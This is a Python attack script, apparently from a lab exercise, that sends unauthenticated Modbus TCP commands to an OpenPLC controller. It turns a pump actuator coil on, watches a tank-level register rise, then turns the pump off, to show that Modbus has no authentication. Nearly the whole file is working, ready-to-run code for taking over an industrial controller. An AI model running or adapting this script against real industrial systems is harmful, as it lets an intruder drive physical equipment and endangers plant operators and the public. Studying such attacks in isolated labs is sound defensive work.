#!/usr/bin/env python3
"""
Unauthenticated Modbus TCP command against an OpenPLC target.

Demonstrates that the Modbus protocol has no authentication: an attacker
on the network can command a PLC exactly like the legitimate HMI.

Lab use only. Target is an isolated VM.

Dependencies:
    pip install pymodbus --break-system-packages
Usage:
    python3 attack.py
"""

import time
from pymodbus.client import ModbusTcpClient

PLC = "10.0.2.4"   # OpenPLC target (adjust to your lab IP)
PORT = 502
COIL = 0           # coil 0 = pump actuator
REG = 0            # holding register 0 = tank level

client = ModbusTcpClient(PLC, port=PORT)
client.connect()


def set_pump(state: bool) -> None:
    client.write_coil(COIL, state)
    print(f"[+] Coil {COIL} = {'ON (ff00)' if state else 'OFF (0000)'}")


def read_level() -> None:
    r = client.read_holding_registers(REG, count=1)
    print(f"[i] Tank level: {r.registers[0]}")


def main() -> None:
    set_pump(True)             # attacker turns the pump ON
    for _ in range(5):
        time.sleep(1)
        read_level()           # watch the level rise
    set_pump(False)            # attacker turns the pump OFF
    client.close()


if __name__ == "__main__":
    main()
